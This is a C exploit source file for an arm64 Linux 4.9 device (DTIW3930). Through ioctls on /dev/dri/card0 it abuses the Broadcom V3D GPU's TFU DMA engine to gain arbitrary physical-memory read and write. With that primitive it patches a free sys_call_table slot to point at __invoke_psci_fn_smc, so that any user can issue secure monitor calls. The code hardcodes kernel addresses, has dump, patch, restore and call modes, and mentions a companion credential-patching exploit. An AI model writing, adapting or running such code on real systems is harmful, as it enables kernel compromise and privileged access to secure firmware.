// smccall.c - issue arbitrary SMCs by redirecting a free sys_call_table slot
// to __invoke_psci_fn_smc, via the brcmv3d TFU arbitrary-phys R/W primitive.
// Kernel 4.9.336 arm64, DTIW3930. Reuses credpatch.c DMA primitive verbatim.
//
// Addresses (RE from vmlinux, text_base=0xffffff8008208000, VA->phys kimage = VA-0xffffff7fc8200000):
//   sys_call_table   runtime VA = 0xffffff8008d4a000   (bound 435; adrp x27 @0x820c600) -> phys 0x40b4a000
//   __invoke_psci_fn_smc VA     = 0xffffff800868186c   (fid,a0,a1,a2)->smc #0->res.a0
//   sys_ni_syscall VA           = 0xffffff8008256684   (marks free/unimplemented slots)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>

#define GMEM_ALLOCATE 0xC0186441u
#define GMEM_MAP      0xC0106442u
#define CREATE_EXT    0xC0286443u
#define GEM_CLOSE     0x40086409u
#define SUBMIT_TFU    0x40106449u
#define WAIT_JOBS     0x4028644Bu

#define SCT_VA   0xffffff8008d4a000ull
#define SCT_PHYS 0x40b4a000ull
#define PSCI_SMC_VA 0xffffff800868186cull
#define NI_VA       0xffffff8008256684ull
#define KIMAGE_SUB  0xffffff7fc8200000ull

static int fd; static uint32_t jobid=1;
static uint32_t ge, gn;
static uint32_t cur_ext_handle=0; static uint64_t cur_ext_page=~0ull;
static void *nb;

static int alloc_bo(uint32_t sz,uint32_t*h,uint32_t*g){uint32_t al[6]={0};al[0]=sz;al[1]=2;int r=ioctl(fd,GMEM_ALLOCATE,al);*h=al[2];*g=al[3];return r<0?-errno:0;}
static void* map_bo(uint32_t h,uint32_t sz){uint32_t mp[4]={h,0,0,0};if(ioctl(fd,GMEM_MAP,mp))return MAP_FAILED;uint64_t o=*(uint64_t*)&mp[2];return mmap(0,sz,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)o);}
static int create_ext(uint64_t phys,uint32_t sz,uint32_t*h,uint32_t*g){uint32_t we[10]={0};we[0]=(uint32_t)phys;we[1]=(uint32_t)(phys>>32);we[2]=sz;we[8]=dup(fd);int r=ioctl(fd,CREATE_EXT,we);*h=we[4];*g=we[5];return r<0?-errno:0;}
static int tfu_copy64(uint32_t sva,uint32_t dva){
    uint32_t d[68]={0}; d[0]=jobid++; d[2]=3; d[54]=(16u<<9); d[55]=sva; d[58]=8; d[60]=dva|(6u<<3); d[61]=(4u<<16)|4u;
    struct{uint32_t c,p;uint64_t ptr;}a; a.c=1;a.p=0;a.ptr=(uint64_t)(uintptr_t)d;
    int r=ioctl(fd,SUBMIT_TFU,&a);
    if(r==0){uint64_t j=jobid-1; struct{uint32_t n1,p1;uint64_t a1;uint32_t n2,p2;uint64_t a2;uint32_t p3,to;}w={0}; w.n1=1;w.a1=(uint64_t)(uintptr_t)&j;w.to=2000; ioctl(fd,WAIT_JOBS,&w);}
    usleep(12000); return r<0?-errno:0;
}
static int ensure_ext_page(uint64_t phys){
    uint64_t page = phys & ~0xFFFull;
    if(page==cur_ext_page) return 0;
    if(cur_ext_handle){uint32_t ce[2]={cur_ext_handle,0}; ioctl(fd,GEM_CLOSE,ce); cur_ext_handle=0;}
    uint32_t he,g; if(create_ext(page,0x1000,&he,&g)) return -1;
    cur_ext_handle=he; ge=g; cur_ext_page=page; return 0;
}
static int read_phys(uint64_t phys,void*out,uint32_t len){
    uint64_t blk = phys & ~0x3full;
    if(ensure_ext_page(blk)) return -1;
    uint32_t pgoff=(uint32_t)(blk & 0xFFF);
    memset(nb,0,64);
    if(tfu_copy64(ge+pgoff, gn)) return -1;
    memcpy(out,(char*)nb+(uint32_t)(phys-blk),len);
    return 0;
}
static uint64_t read_q(uint64_t phys){uint64_t v=0; read_phys(phys,&v,8); return v;}
static int write_blk64(uint64_t blk_phys,const unsigned char*blk64){
    if(ensure_ext_page(blk_phys)) return -1;
    uint32_t pgoff=(uint32_t)(blk_phys & 0xFFF);
    memcpy(nb,blk64,64);
    return tfu_copy64(gn, ge+pgoff);
}
static void thrash(void){ size_t N=24*1024*1024; volatile unsigned char*j=malloc(N); if(j){for(size_t k=0;k<N;k+=64)j[k]^=0xa5; for(size_t k=0;k<N;k+=64)j[k]^=0xa5; } }

// write 8 bytes at an 8-aligned phys via RMW of its 64B block
static int write_q(uint64_t phys,uint64_t val){
    uint64_t blk=phys & ~0x3full; unsigned char b[64];
    if(read_phys(blk,b,64)) return -1;
    *(uint64_t*)(b+(uint32_t)(phys-blk))=val;
    return write_blk64(blk,b);
}

int main(int argc,char**argv){
    fd=open("/dev/dri/card0",O_RDWR); if(fd<0){perror("open card0");return 1;}
    uint32_t hn; if(alloc_bo(0x1000,&hn,&gn)){printf("alloc fail\n");return 1;}
    nb=map_bo(hn,0x1000); if(nb==MAP_FAILED){printf("map fail\n");return 1;}

    const char*mode = argc>1?argv[1]:"dump";

    if(!strcmp(mode,"dump")){
        printf("[*] sys_call_table phys=0x%llx\n",(unsigned long long)SCT_PHYS);
        for(int i=0;i<8;i++){uint64_t v=read_q(SCT_PHYS+i*8); printf("  tbl[%d]=0x%llx\n",i,(unsigned long long)v);}
        printf("[*] scanning 0..434 for free slots (==sys_ni 0x%llx):\n",(unsigned long long)NI_VA);
        int found=0;
        for(int i=0;i<435 && found<12;i++){uint64_t v=read_q(SCT_PHYS+i*8); if(v==NI_VA){printf("  FREE slot %d\n",i);found++;}}
        if(!found)printf("  (none matched NI_VA exactly; dump wider manually)\n");
    }
    else if(!strcmp(mode,"patch")){
        int N=atoi(argv[2]);
        uint64_t cur=read_q(SCT_PHYS+N*8);
        printf("[*] tbl[%d] before=0x%llx\n",N,(unsigned long long)cur);
        if(write_q(SCT_PHYS+N*8, PSCI_SMC_VA)){printf("write fail\n");return 1;}
        thrash();
        uint64_t now=read_q(SCT_PHYS+N*8);
        printf("[*] tbl[%d] after =0x%llx (want 0x%llx)\n",N,(unsigned long long)now,(unsigned long long)PSCI_SMC_VA);
    }
    else if(!strcmp(mode,"restore")){
        int N=atoi(argv[2]);
        if(write_q(SCT_PHYS+N*8, NI_VA)){printf("write fail\n");return 1;}
        thrash();
        printf("[*] tbl[%d] restored to NI\n",N);
    }
    else if(!strcmp(mode,"call")){
        // smccall call N fid [a0 a1 a2]
        long N=strtol(argv[2],0,0);
        unsigned long fid=strtoul(argv[3],0,0);
        unsigned long a0=argc>4?strtoul(argv[4],0,0):0;
        unsigned long a1=argc>5?strtoul(argv[5],0,0):0;
        unsigned long a2=argc>6?strtoul(argv[6],0,0):0;
        thrash(); // ensure dispatch reads fresh table entry
        errno=0;
        long r=syscall(N,fid,a0,a1,a2);
        printf("[SMC] fid=0x%lx a0=0x%lx a1=0x%lx a2=0x%lx -> ret=0x%lx (%ld) errno=%d\n",
               fid,a0,a1,a2,(unsigned long)r,r,errno);
    }
    close(fd); return 0;
}
